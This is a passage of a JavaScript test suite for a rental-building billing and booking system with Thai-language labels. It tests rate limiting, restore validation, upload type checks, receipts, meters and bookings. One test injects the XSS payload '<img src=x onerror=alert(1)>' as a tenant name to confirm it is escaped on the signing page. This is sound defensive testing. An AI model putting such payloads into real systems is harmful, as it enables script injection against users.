  const sigIds = readRows_(SHEETS.SIGN_LINKS).map(r => r.signatureBlobRef).filter(Boolean);
  check('รูปลายเซ็นอยู่ในที่อ้างถึง (ล้างรูปกำพร้าไม่ลบ)', billImageRefsAmong_(sigIds)[sigIds[0]], true);

  // ---- จำกัดความถี่ต่อ IP ----
  resetRate();
  const wrong = n => Array.from({ length: n }, () => pub({ action: 'sign.view', token: 'B'.repeat(32) }, '198.51.100.99'));
  const w20 = wrong(SIGN_FAIL_MAX);
  const w21 = pub({ action: 'sign.view', token: 'B'.repeat(32) }, '198.51.100.99');
  check('เดากุญแจผิดครบ 20 ครั้ง → ครั้งต่อไปถูกบล็อก (429) แม้ใช้กุญแจถูก · IP อื่นยังใช้ได้', [w20.every(r => r.status === 404), w21.status, pub({ action: 'sign.view', token: tokB1 }, '198.51.100.99').status, pub({ action: 'sign.view', token: tokB1 }, '198.51.100.1').ok], [true, 429, 429, true]);
  resetRate();
  check('นับถึงหน้าต่างเวลา: ผ่านไป 10 นาทีแล้วใช้ได้อีก', (() => { wrong(SIGN_FAIL_MAX); const e = SIGN_RATE_[Object.keys(SIGN_RATE_)[0]]; e.fail = e.fail.map(x => x - SIGN_RATE_WINDOW_MS - 1); e.req = e.req.map(x => x - SIGN_RATE_WINDOW_MS - 1); return pub({ action: 'sign.view', token: tokB1 }, '198.51.100.99').ok; })(), true);
  resetRate();

  // ---- ไฟล์สำรอง/กู้คืน ----
  const dumpS = billBackupDump_();
  check('สำรอง Drive: SignLinks ไม่มีแฮชกุญแจ · ไม่มีกุญแจ · มีลายเซ็นอ้างอิง', [dumpS.sheets.SignLinks.length > 0, dumpS.sheets.SignLinks.every(r => r.tokenHash === ''), JSON.stringify(dumpS).indexOf(tok3) < 0, JSON.stringify(dumpS).indexOf(signHash_(tok3)) < 0, dumpS.privacy.SignLinks], [true, true, true, true, 'stripped']);
  const curS = JSON.stringify(readRows_(SHEETS.SIGN_LINKS)), curD0 = readRows_(SHEETS.TENANT_DOCS).length;
  as('tenantDoc.save', { tenantId: findRow_(SHEETS.TENANCIES, TA.id).tenantId, dataUrl: PNG });
  const curD = JSON.stringify(readRows_(SHEETS.TENANT_DOCS));
  const forged = [{ id: 'SGN-forged', tenancyId: TB.id, tokenHash: signHash_('F'.repeat(32)), createdAt: '2026-01-01', expiresAt: '2099-01-01' }];
  const imp = importAll_({ data: { sheets: { SignLinks: forged, TenantDocs: [{ id: 'TDC-forged', tenantId: 'x', blobRef: 'PID-x' }] }, billSettings: [] }, mode: 'replace' });
  check('กู้คืนแบบแทนที่ไม่แตะ SignLinks/TenantDocs (ของเดิมอยู่ครบ · ไม่มีแถวปลอม) · ลิงก์ปลอมใช้ไม่ได้', [JSON.stringify(readRows_(SHEETS.SIGN_LINKS)) === curS, JSON.stringify(readRows_(SHEETS.TENANT_DOCS)) === curD, imp.SignLinks.indexOf('ข้าม') === 0, imp.TenantDocs.indexOf('ข้าม') === 0, pub({ action: 'sign.view', token: 'F'.repeat(32) }).ok], [true, true, true, true, false]);
  const imp2 = importAll_({ data: { sheets: { SignLinks: forged, TenantDocs: [] }, billSettings: [] }, mode: 'merge' });
  check('กู้คืนแบบเพิ่มก็ไม่เพิ่มแถวลิงก์ปลอม', [JSON.stringify(readRows_(SHEETS.SIGN_LINKS)) === curS, readRows_(SHEETS.TENANT_DOCS).length], [true, curD0 + 1]);

  // ---- รีวิว F ข้อ 3: รูปบัตรต้องเป็นรูปจริงตามชนิดที่ประกาศ ----
  const tidA = findRow_(SHEETS.TENANCIES, TA.id).tenantId;
  const jpg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0x10]), Buffer.from('JFIF'), Buffer.alloc(40, 1)]).toString('base64');
  const webp = Buffer.concat([Buffer.from('RIFF'), Buffer.from([40, 0, 0, 0]), Buffer.from('WEBPVP8 '), Buffer.alloc(40, 1)]).toString('base64');
  const txt = Buffer.from('<html>not an image at all, just text pretending</html>').toString('base64');
  const sv = d => as('tenantDoc.save', { tenantId: tidA, dataUrl: d });
  [SHEETS.TENANT_DOCS].forEach(clearSheet_);
  check('รูปบัตร: ไฟล์จริง PNG/JPEG/WebP รับ', [sv(PNG).ok, sv('data:image/jpeg;base64,' + jpg).ok, sv('data:image/webp;base64,' + webp).ok], [true, true, true]);
  check('รูปบัตร: ประกาศชนิดไม่ตรงเนื้อไฟล์ → ปฏิเสธ (ข้อความที่ปลอมเป็นรูป · PNG ประกาศเป็น JPEG · JPEG ประกาศเป็น PNG)', [sv('data:image/png;base64,' + txt).ok, sv('data:image/jpeg;base64,' + PNG.split(',')[1]).ok, sv('data:image/png;base64,' + jpg).ok, sv('data:image/webp;base64,' + jpg).ok], [false, false, false, false]);
  check('รูปบัตร: base64 ผิดรูป (ความยาวไม่ลงตัว) → ปฏิเสธ · ไม่มีแถว/รูปค้างจากที่ปฏิเสธ', [sv('data:image/png;base64,' + PNG.split(',')[1].slice(0, -3)).ok, readRows_(SHEETS.TENANT_DOCS).length], [false, 3]);

  [SHEETS.SIGN_LINKS, SHEETS.TENANT_DOCS, SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}
onCloudflare_ = _cfHost;

console.log('\n── 2c-8. รอบแก้สุดท้าย: ย้ายวันเข้าพัก · มิเตอร์ตั้งต้น · จบการเข้าพัก · เลขเงินประกัน · ล้างตารางความถี่ · XSS หน้าเซ็น ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_METERS, SHEETS.SIGN_LINKS, SHEETS.ROOM_CONDITIONS, SHEETS.BILL_INVOICES, SHEETS.FINANCE].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const props = PropertiesService.getScriptProperties();
  ['RI', 'RD', 'RC'].forEach(pf => ['202503', '202504', '202505', '202506'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  const mkTen = (room, name, moveIn) => as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '08' + room + '00000' }, moveInDate: moveIn || '2025-03-01', contractStart: moveIn || '2025-03-01', contractMonths: 12 } }).data.tenancy.id;
  const L = (satang, label, key) => ({ key: key || 'other', label: label || 'ค่าเช่า', satang: satang });
  const draft = (tid, kind, lines, extra) => as('movein.draft.save', { record: Object.assign({ tenancyId: tid, kind: kind, lines: lines }, extra || {}) });
  const rows = () => readRows_(SHEETS.MOVEIN_RECEIPTS);
  const fresh = id => { const r = findRow_(SHEETS.MOVEIN_RECEIPTS, id); return r ? r.updatedAt : undefined; };
  const conf = (id, extra) => as('movein.confirm', Object.assign({ id: id, payDate: '2025-03-10', channel: 'เงินสด', expectUpdatedAt: fresh(id) }, extra || {}));
  const tn = id => findRow_(SHEETS.TENANCIES, id);
  const setDate = (id, d) => as('tenancy.save', { record: { id: id, moveInDate: d } });

  // ---- ข้อ 1: ย้ายเดือนวันเข้าพัก ----
  const A = mkTen('411', 'ผู้เช่าเอ 411', '2025-03-01');
  const dA = draft(A, 'RI', [L(400000, 'ค่าเช่า', 'rent')]);
  const mv1 = setDate(A, '2025-04-05');
  check('ร่าง RI: ย้ายเดือนวันเข้าพักได้ · forMonth ของร่างตามเดือนใหม่ · มีคำเตือน', [mv1.ok, tn(A).moveInDate, findRow_(SHEETS.MOVEIN_RECEIPTS, dA.data.receipt.id).forMonth, (mv1.data.warnings || []).some(w => /ร่างใบ RI/.test(w))], [true, '2025-04-05', '2025-04', true]);
  const cA = conf(dA.data.receipt.id, { payDate: '2025-04-06' });
  check('ยืนยัน RI: forMonth คำนวณจากการเข้าพักเสมอ (2025-04) · เลขตามเดือนที่รับเงิน', [cA.ok, cA.data.receipt.forMonth, cA.data.receipt.docNo], [true, '2025-04', 'RI202504000001']);
  const mvSame = setDate(A, '2025-04-20'), mvOther = setDate(A, '2025-05-01');
  check('มี RI ออกแล้ว: เดือนเดิมเปลี่ยนวันได้ · เปลี่ยนเดือน → ปฏิเสธ "ยกเลิกใบ RI ก่อน" · วันที่เดิมไม่เปลี่ยน', [mvSame.ok, mvOther.ok, /ยกเลิกใบ RI ก่อน/.test(mvOther.error || ''), tn(A).moveInDate], [true, false, true, '2025-04-20']);
  const mvRoom = as('tenancy.save', { record: { id: A, room: '412' } });
  check('มี RI ออกแล้ว: ย้ายห้องผ่านหน้าแก้ไขไม่ได้/ไม่เปลี่ยนห้อง (ห้องเดิมคงอยู่)', [tn(A).room], ['411']);
  as('movein.cancel', { id: cA.data.receipt.id, reason: 'ทดสอบ' });
  check('ยกเลิก RI แล้ว: ย้ายเดือนได้อีก', [setDate(A, '2025-05-01').ok, tn(A).moveInDate], [true, '2025-05-01']);

  // ---- ข้อ 2: มิเตอร์ตั้งต้นของตัวช่วย ----
  const B = mkTen('412', 'ผู้เช่าบี 412', '2025-03-01');
  const mm = as('movein.meter.save', { tenancyId: B, elec: 100, water: 50 });
  const meterRows = room => readRows_(SHEETS.BILL_METERS).filter(m => String(m.room) === room && m.type === 'ตั้งต้น');
  check('มิเตอร์ตั้งต้นของตัวช่วย: เดือน 2025-03 (ไฟ+น้ำ)', [mm.ok, meterRows('412').map(m => m.month).sort()], [true, ['2025-03', '2025-03']]);
  const mvB = setDate(B, '2025-04-02');
  check('ย้ายเดือนเข้าพัก: มิเตอร์ตั้งต้นย้ายตามไปเดือนใหม่ (ค่าเลขคงเดิม) · มีคำเตือน', [mvB.ok, meterRows('412').map(m => m.month).sort(), meterRows('412').map(m => Number(m.value)).sort((x, y) => x - y), (mvB.data.warnings || []).some(w => /มิเตอร์/.test(w))], [true, ['2025-04', '2025-04'], [50, 100], true]);
  const C = mkTen('414', 'ผู้เช่าซี 413', '2025-03-01');
  as('movein.meter.save', { tenancyId: C, elec: 10 });
  insertRow_(SHEETS.BILL_METERS, { id: 'BM-later', room: '414', kind: 'ไฟ', month: '2025-04', type: 'รายเดือน', value: 30, history: '[]' });
  const mvC = setDate(C, '2025-05-01');
  check('มีเลขมิเตอร์ของเดือนหลังจากนั้นแล้ว → ปฏิเสธย้ายเดือน (ไม่แตะมิเตอร์ · วันที่ไม่เปลี่ยน)', [mvC.ok, /มิเตอร์/.test(mvC.error || ''), tn(C).moveInDate, meterRows('414').map(m => m.month)], [false, true, '2025-03-01', ['2025-03']]);
  const D = mkTen('415', 'ผู้เช่าดี 414', '2025-03-01');
  insertRow_(SHEETS.BILL_METERS, { id: 'BM-manual', room: '415', kind: 'ไฟ', month: '2025-03', type: 'ตั้งต้น', value: 7, note: 'กรอกเอง', history: '[]' });
  const mvD = setDate(D, '2025-04-01');
  check('มิเตอร์ตั้งต้นที่ไม่ได้สร้างโดยตัวช่วย → ปฏิเสธย้ายเดือน · ไม่ขยับ', [mvD.ok, /มิเตอร์/.test(mvD.error || ''), meterRows('415').map(m => m.month)], [false, true, ['2025-03']]);

  // ---- ข้อ 4: จบการเข้าพัก ----
  const E = mkTen('416', 'ผู้เช่าอี 415', '2025-03-01');
  const dE1 = draft(E, 'RI', [L(100000, 'ค่าเช่า', 'rent')]), dE2 = draft(E, 'RD', [L(100000, 'เงินประกัน', 'deposit')]);
  const endE = as('tenancy.end', { id: E, moveOutDate: '2025-03-31' });
  check('จบการเข้าพัก: ร่าง RI/RD ถูกยกเลิกอัตโนมัติ · แจ้งจำนวน', [endE.ok, endE.data.cancelledDrafts, [dE1, dE2].map(d => findRow_(SHEETS.MOVEIN_RECEIPTS, d.data.receipt.id).status)], [true, 2, ['ยกเลิก', 'ยกเลิก']]);
  const sE = draft(E, 'RI', [L(1000)]);
  check('การเข้าพักที่จบแล้ว: สร้างร่างใหม่ไม่ได้', [sE.ok], [false]);
  const F = mkTen('511', 'ผู้เช่าเอฟ 416', '2025-03-01');
  const dF1 = draft(F, 'RI', [L(100000, 'ค่าเช่า', 'rent')]), dF2 = draft(F, 'RD', [L(100000, 'เงินประกัน', 'deposit')]);
  const cF = conf(dF1.data.receipt.id);
  const endF = as('tenancy.end', { id: F, moveOutDate: '2025-03-31' });
  check('จบการเข้าพัก: ใบที่ออกแล้วไม่ถูกแตะ · เฉพาะร่าง RD ถูกยกเลิก', [cF.ok, endF.data.cancelledDrafts, findRow_(SHEETS.MOVEIN_RECEIPTS, dF1.data.receipt.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, dF2.data.receipt.id).status], [true, 1, 'ออกแล้ว', 'ยกเลิก']);
  const G = mkTen('512', 'ผู้เช่าจี 417', '2025-03-01');
  const dG = draft(G, 'RI', [L(100000, 'ค่าเช่า', 'rent')]);
  const gRow = tn(G); updateRow_(SHEETS.TENANCIES, gRow._row, Object.assign({}, gRow, { status: TENANCY_ENDED }));
  const cG = conf(dG.data.receipt.id), sG = as('movein.draft.save', { record: { id: dG.data.receipt.id, lines: [L(5)] }, expectUpdatedAt: fresh(dG.data.receipt.id) });
  check('การเข้าพักไม่ active: ยืนยัน/แก้ร่างที่เหลืออยู่ไม่ได้ · ไม่ออกเลข', [cG.ok, sG.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, dG.data.receipt.id).docNo || ''], [false, false, '']);

  // ---- ข้อ 5: เลขเงินประกัน ----
  const H = mkTen('514', 'ผู้เช่าเอช 418', '2025-03-01');
  const dH = draft(H, 'RD', [L(200000, 'เงินประกัน', 'deposit')]);
  const cH = conf(dH.data.receipt.id);
  check('ยืนยัน RD: เขียนเลข RD + ยอดลงข้อมูลเงินประกันของการเข้าพัก', [cH.ok, tn(H).depositDocNo, Number(tn(H).depositSatang)], [true, cH.data.receipt.docNo, 200000]);
  const xH = as('movein.cancel', { id: cH.data.receipt.id, reason: 'ทดสอบ' });
  check('ยกเลิก RD: ล้างเลข RD ออกจากการเข้าพัก', [xH.ok, tn(H).depositDocNo || ''], [true, '']);

  // ---- ข้อ 6/9: ออกแทนต่อเนื่อง · จ่ายคนละเดือนกับ forMonth ----
  const I = mkTen('515', 'ผู้เช่าไอ 421', '2025-03-01');
  const i1 = draft(I, 'RI', [L(300000, 'ค่าเช่า', 'rent')]);
  const ci1 = conf(i1.data.receipt.id, { payDate: '2025-04-02' });
  const fin1 = findRow_(SHEETS.FINANCE, ci1.data.receipt.financeId);
  check('RI เดือนเข้าพัก 2025-03 จ่ายเดือน 2025-04: เลขตามเดือนที่รับเงิน · Finance วันที่/เดือนบิลถูก', [ci1.ok, ci1.data.receipt.docNo, ci1.data.receipt.forMonth, !!fin1 && fin1.billMonth, !!fin1 && String(fin1.date).slice(0, 10), !!fin1 && Number(fin1.amount)], [true, 'RI202504000002', '2025-03', '2025-03', '2025-04-02', 3000]);
  as('movein.cancel', { id: ci1.data.receipt.id, reason: 'ผิด 1' });
  const i2 = draft(I, 'RI', [L(310000, 'ค่าเช่า', 'rent')], { replacesDocNo: ci1.data.receipt.docNo });
  const ci2 = conf(i2.data.receipt.id, { payDate: '2025-04-03' });
  as('movein.cancel', { id: ci2.data.receipt.id, reason: 'ผิด 2' });
  const i3 = draft(I, 'RI', [L(320000, 'ค่าเช่า', 'rent')], { replacesDocNo: ci2.data.receipt.docNo });
  const ci3 = conf(i3.data.receipt.id, { payDate: '2025-04-04' });
  check('ยกเลิก+ออกแทนต่อเนื่อง: เลขเดินหน้าไม่ซ้ำ · อ้างเลขล่าสุดที่ยกเลิก · รายรับเหลือใบเดียว', [ci2.data.receipt.docNo, ci3.data.receipt.docNo, i3.data.receipt.replacesDocNo, [ci1, ci2, ci3].map(c => readRows_(SHEETS.FINANCE).filter(f => String(f.note || '').indexOf(c.data.receipt.docNo) === 0).length)], ['RI202504000003', 'RI202504000004', 'RI202504000003', [0, 0, 1]]);

  // ---- ข้อ 9: การเข้าพักที่สองห้องเดิมเดือนถัดไป ----
  const J1 = mkTen('516', 'ผู้เช่าเจ 422', '2025-03-01');
  const j1 = conf(draft(J1, 'RI', [L(300000, 'ค่าเช่า', 'rent')]).data.receipt.id, { payDate: '2025-03-02' });
  as('tenancy.end', { id: J1, moveOutDate: '2025-03-31' });
  const J2 = mkTen('516', 'ผู้เช่าเคเก่า 422', '2025-06-01');
  const j2 = conf(draft(J2, 'RI', [L(300000, 'ค่าเช่า', 'rent')]).data.receipt.id, { payDate: '2025-06-02' });
  check('ห้องเดิมผู้เช่าคนใหม่เข้าเดือนถัดไป: RI ใหม่ออกได้ · forMonth ถูก · ใบของผู้เช่าเก่าไม่ถูกแตะ', [j1.ok, j2.ok, j2.ok && j2.data.receipt.forMonth, j2.ok && j2.data.receipt.docNo, findRow_(SHEETS.MOVEIN_RECEIPTS, j1.data.receipt.id).status], [true, true, '2025-06', 'RI202506000001', 'ออกแล้ว']);

  // ---- ข้อ 7: ตรวจบิลซ้อน ใช้ห้องเป็นตัวสำรองเมื่อชื่อผู้เช่าตรงเท่านั้น ----
  const K = mkTen('311', 'สมชาย ใจดี', '2025-03-01');
  insertRow_(SHEETS.BILL_INVOICES, { id: 'INV-old1', room: '311', month: '2025-03', status: 'ออกแล้ว', tenant: 'คนอื่นเลย', docNo: 'INV202503000901', tenancyId: '' });
  const kOther = draft(K, 'RI', [L(300000, 'ค่าเช่า', 'rent')]), kcOther = conf(kOther.data.receipt.id);
  check('บิลเก่า (ไม่ผูกการเข้าพัก) ชื่อผู้เช่าไม่ตรง: ไม่ขวางการออก RI', [kcOther.ok], [true]);
  as('movein.cancel', { id: kcOther.data.receipt.id, reason: 'ทดสอบ' });
  const bRow = findRow_(SHEETS.BILL_INVOICES, 'INV-old1'); updateRow_(SHEETS.BILL_INVOICES, bRow._row, Object.assign({}, bRow, { tenant: 'สมชาย ใจดี' }));
  const kSame = draft(K, 'RI', [L(300000, 'ค่าเช่า', 'rent')]);
  check('บิลเก่าชื่อผู้เช่าตรงกัน: ขวาง RI เดือนเดียวกัน (กันเก็บซ้ำ)', [kSame.ok, /ออกบิลค่าเช่า/.test(kSame.error || '')], [false, true]);

  // ---- ข้อ 10: ล้างตารางความถี่ ----
  const nowMs = Date.now();
  SIGN_RATE_ = {};
  for (let i = 0; i < 250; i++) SIGN_RATE_['old' + i] = { req: [nowMs - 3600e3], fail: [] };
  signRateOk_('fresh-ip', false);
  check('ตารางจำกัดความถี่: รายการเก่านอกหน้าต่างเวลาถูกกวาด · รายการใหม่อยู่', [Object.keys(SIGN_RATE_).length, !!SIGN_RATE_['fresh-ip']], [1, true]);
  SIGN_RATE_ = {};
  for (let i = 0; i < SIGN_RATE_MAX_KEYS + 50; i++) SIGN_RATE_['ip' + i] = { req: [nowMs], fail: [] };
  signRateOk_('another', false);
  check('ตารางจำกัดความถี่: เกินเพดานจำนวน IP → ล้างทั้งหมด ไม่บวมไม่จบ', [Object.keys(SIGN_RATE_).length <= SIGN_RATE_MAX_KEYS], [true]);
  SIGN_RATE_ = {};

  // ---- ข้อ 11: ชื่อผู้เช่าเป็นโค้ดอันตราย ต้องถูก escape ในหน้าเซ็น ----
  const X = mkTen('312', 'ผู้เช่าเอ็กซ์ 424', '2026-12-01');
  const xt = tn(X), xTen = findRow_(SHEETS.TENANTS, xt.tenantId);
  updateRow_(SHEETS.TENANTS, xTen._row, Object.assign({}, xTen, { name: '<img src=x onerror=alert(1)>' }));
  const xl = as('signLink.issue', { tenancyId: X });
  const xv = signPublic_({ action: 'sign.view', token: xl.data.token }, { ip: '203.0.113.77', ua: 'UA-xss' });
  const xh = JSON.stringify(xv);
  check('XSS: ชื่อผู้เช่าเป็นแท็ก → สัญญาในหน้าเซ็นไม่มี <img จริง · มี &lt;img (escape) ', [xv.ok, /<img/i.test((xv.data || {}).contractHtml || ''), /&lt;img/.test((xv.data || {}).contractHtml || ''), xh.indexOf('onerror=alert') >= 0 ? /&lt;img[^>]*onerror/.test((xv.data || {}).contractHtml || '') : true], [true, false, true, true]);

  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_METERS, SHEETS.SIGN_LINKS, SHEETS.ROOM_CONDITIONS, SHEETS.BILL_INVOICES, SHEETS.FINANCE].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}
console.log('\n── 2d-1. จองห้อง: ค่าตั้ง · ตาราง Bookings · booking.save/list/get · หนึ่งห้องจองได้หนึ่งรายการ ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  const props = PropertiesService.getScriptProperties();
  ['202504', '202505', '202506'].forEach(m => ['RB', 'RI', 'RD'].forEach(pf => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  ['bill_rb_horga_last', 'bill_booking_fee_default', 'bill_booking_channels', 'bill_ri_horga_last', 'bill_rd_horga_last', 'bill_rc_horga_last'].forEach(k => setSetting_(k, ''));
  horgaSeqReset_();

  // ---- ตาราง/เส้นทาง/สิทธิ์ ----
  check('Bookings อยู่ใน BILL_SHEETS · ไม่ซิงก์ · มีช่องครบตามสเปก · MoveInReceipts มี bookingId · MOVEIN_KINDS มี RB',
    [BILL_SHEETS.indexOf('Bookings') >= 0, syncable_('Bookings'),
      ['id', 'room', 'tenantId', 'bookedAt', 'channel', 'expectedMoveIn', 'feeSatang', 'note', 'status', 'rbId', 'tenancyId', 'cancelledAt', 'cancelledBy', 'cancelReason', 'refundSatang', 'refundDate', 'refundChannel', 'forfeitSatang', 'forfeitFinanceId', 'history', 'updatedAt'].every(k => SCHEMA.Bookings.some(c => c.key === k)),
      SCHEMA.MoveInReceipts.some(c => c.key === 'bookingId'), MOVEIN_KINDS.indexOf('RB') >= 0],
    [true, false, true, true, true]);
  const acts = ['booking.list', 'booking.get', 'booking.save'];
  check('booking.cancel มีเส้นทาง · ADMIN เท่านั้น · เป็นคำสั่งเขียน', [typeof API_ROUTES['booking.cancel'], ed('booking.cancel', { id: 'x', reason: 'abc' }).ok, WRITE_ACTIONS.test('booking.cancel') && MUTATING_ACTIONS.test('booking.cancel')], ['function', false, true]);
  check('คำสั่ง booking มีเส้นทาง · save = WRITE+MUTATING · list/get ไม่ใช่ · booking.cancel = ADMIN_ONLY',
    [acts.filter(a => typeof API_ROUTES[a] !== 'function').length, acts.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a)), ADMIN_ONLY_ACTIONS.test('booking.cancel'), ADMIN_ONLY_ACTIONS.test('booking.save')],
    [0, [false, false, true], true, false]);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('booking.list').ok, as('booking.save', { record: {} }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ค่าตั้ง ----
  const sv = (k, v) => as('billBuilding.save', { values: { [k]: v } });
  check('ค่าตั้ง bill_rb_horga_last: รูปแบบผิดถูกปฏิเสธ · ถูกรับ · ว่างรับได้',
    [sv('bill_rb_horga_last', 'RI202504000007').ok, sv('bill_rb_horga_last', 'RB20250400007').ok, sv('bill_rb_horga_last', 'RB202513000001').ok, sv('bill_rb_horga_last', 'RB202504000003').ok, sv('bill_rb_horga_last', '').ok],
    [false, false, false, true, true]);
  check('ค่าตั้ง bill_booking_fee_default: ติดลบ/ตัวอักษร/ทศนิยม 3 ตำแหน่ง/สูงเกิน ปฏิเสธ · 500 และ 0 และว่างรับได้ (0 = ว่าง)',
    [sv('bill_booking_fee_default', '-1').ok, sv('bill_booking_fee_default', 'abc').ok, sv('bill_booking_fee_default', '1.234').ok, sv('bill_booking_fee_default', '99999999').ok,
      sv('bill_booking_fee_default', '500').ok, billBuildingValues_().bill_booking_fee_default, sv('bill_booking_fee_default', '0').ok, billBuildingValues_().bill_booking_fee_default, sv('bill_booking_fee_default', '').ok],
    [false, false, false, false, true, '500', true, '', true]);
  check('ค่าตั้ง bill_booking_channels: ค่าเริ่มต้นมี 1 ช่องทาง · ว่าง/เกินยาวปฏิเสธ · หนึ่งบรรทัดต่อหนึ่งช่องทาง → เก็บเป็น JSON ไม่ซ้ำ · bookingChannels_ ตามนั้น',
    [bookingChannels_(), sv('bill_booking_channels', '').ok, sv('bill_booking_channels', 'x'.repeat(61)).ok, sv('bill_booking_channels', 'Facebook\n  LINE OA \nFacebook\n\nโทรศัพท์').ok, billBuildingValues_().bill_booking_channels, bookingChannels_()],
    [['จองโดยตรงกับที่พัก'], false, false, true, JSON.stringify(['Facebook', 'LINE OA', 'โทรศัพท์']), ['Facebook', 'LINE OA', 'โทรศัพท์']]);
  sv('bill_booking_channels', JSON.stringify(['จองโดยตรงกับที่พัก', 'Facebook']));
  check('ค่าตั้งการจองอ่านผ่านหน้าตั้งค่า (billBuilding ใน bill.settings)', ['bill_rb_horga_last', 'bill_booking_fee_default', 'bill_booking_channels'].every(k => k in billBuildingValues_()), true);

  // ---- ตัวช่วย ----
  const mkT = (name, phone) => as('tenant.save', { record: { name: name, phone: phone || '0812345678' } }).data.tenant.id;
  const tA = mkT('ผู้จองเอ ทดสอบ', '0811112222'), tB = mkT('ผู้จองบี ทดสอบ', '0822223333'), tC = mkT('ผู้จองซี ทดสอบ', '0833334444');
  const base = { tenantId: tA, bookedAt: '2025-04-01', channel: 'Facebook', expectedMoveIn: '2025-05-01', feeSatang: 0 };
  const bk = (room, extra) => as('booking.save', { record: Object.assign({}, base, { room: room }, extra || {}) });
  const rowOf = id => findRow_(SHEETS.BOOKINGS, id);
  const setSt = (id, st, extra) => { const r = rowOf(id); updateRow_(SHEETS.BOOKINGS, r._row, Object.assign({}, r, { status: st }, extra || {})); };

  // ---- สร้าง ----
  const b1 = bk('211', { note: 'โทรนัดอีกครั้ง' });
  check('จองห้อง 211: สถานะจอง · เก็บเป็นสตางค์ · ไม่มีใบ RB เมื่อค่าจอง 0 · ไม่มีคำเตือน',
    [b1.ok, b1.data.booking.status, b1.data.booking.room, b1.data.booking.feeSatang, b1.data.booking.rbId, b1.data.booking.rb, b1.data.warnings, b1.data.booking.tenantName, b1.data.booking.expectedMoveIn],
    [true, 'จอง', '211', 0, '', null, [], 'ผู้จองเอ ทดสอบ', '2025-05-01']);
  const b1id = b1.data.booking.id;
  setSetting_('bill_booking_fee_default', '300');
  const bDef = bk('212', { feeSatang: undefined });
  check('ไม่ส่งค่าจอง = ใช้ค่าจองเริ่มต้นจากตั้งค่า (300 บาท = 30000 สตางค์) · ส่ง 0 = ไม่เก็บ',
    [bDef.ok, bDef.data.booking.feeSatang, (r => r.ok ? r.data.booking.feeSatang : r.error)(bk('311', { feeSatang: 0, tenantId: tB }))], [true, 30000, 0]);
  setSetting_('bill_booking_fee_default', '');
  const bad = extra => bk('411', extra);
  check('ตรวจข้อมูล: ห้อง/ผู้จอง/วันที่/ช่องทาง/ค่าจองผิด → ปฏิเสธ',
    [bk('999').ok, bad({ tenantId: 'TN-none' }).ok, bad({ tenantId: '' }).ok, bad({ expectedMoveIn: '' }).ok, bad({ expectedMoveIn: '2025-02-30' }).ok, bad({ bookedAt: 'วันนี้' }).ok, bad({ channel: '' }).ok, bad({ channel: 'ย'.repeat(61) }).ok,
      bad({ feeSatang: -1 }).ok, bad({ feeSatang: 10.5 }).ok, bad({ feeSatang: '1e3' }).ok, bad({ feeSatang: 'abc' }).ok, bad({ feeSatang: 1e12 }).ok, bad({ note: 'ก'.repeat(501) }).ok, bk('').ok],
    Array(15).fill(false));
  check('ตรวจไม่ผ่านแล้วไม่มีแถวค้าง: มีแค่ 3 การจอง (211, 212, 213)', readRows_(SHEETS.BOOKINGS).length, 3);

  // ---- หนึ่งห้องหนึ่งการจอง ----
  const dup = bk('211', { tenantId: tB });
  check('ห้องเดียวกันมีการจอง "จอง" อยู่แล้ว → ปฏิเสธ (ข้อความบอกวิธีแก้) · ตารางไม่เพิ่ม', [dup.ok, /มีการจองที่ยังไม่เข้าพัก/.test(dup.error || ''), readRows_(SHEETS.BOOKINGS).length], [false, true, 3]);
  const b1e = as('booking.save', { record: { id: b1id, room: '211', tenantId: tA, expectedMoveIn: '2025-05-05', channel: 'Facebook', note: 'แก้วัน' }, expectUpdatedAt: b1.data.booking.updatedAt });
  check('แก้การจองของตัวเอง (ห้องเดิม) ได้ ไม่ชนตัวเอง · ประวัติ 2 รายการ · รหัสเดิม', [b1e.ok, b1e.data.booking.id, b1e.data.booking.expectedMoveIn, b1e.data.booking.history.length, b1e.data.booking.bookedAt, b1e.data.booking.createdAt === b1.data.booking.createdAt], [true, b1id, '2025-05-05', 2, '2025-04-01', true]);
  const stale = as('booking.save', { record: { id: b1id, room: '211', tenantId: tA, expectedMoveIn: '2025-05-06', channel: 'Facebook' }, expectUpdatedAt: '1999-01-01T00:00:00.000Z' });
  const noExp = as('booking.save', { record: { id: b1id, room: '211', tenantId: tA, expectedMoveIn: '2025-05-06', channel: 'Facebook' } });
  check('แก้โดยย้ายไปห้องที่มีการจองอยู่ (212) → ปฏิเสธ · updatedAt เก่า → ปฏิเสธ · ไม่ส่ง expectUpdatedAt → ปฏิเสธ · ข้อมูลไม่เปลี่ยน',
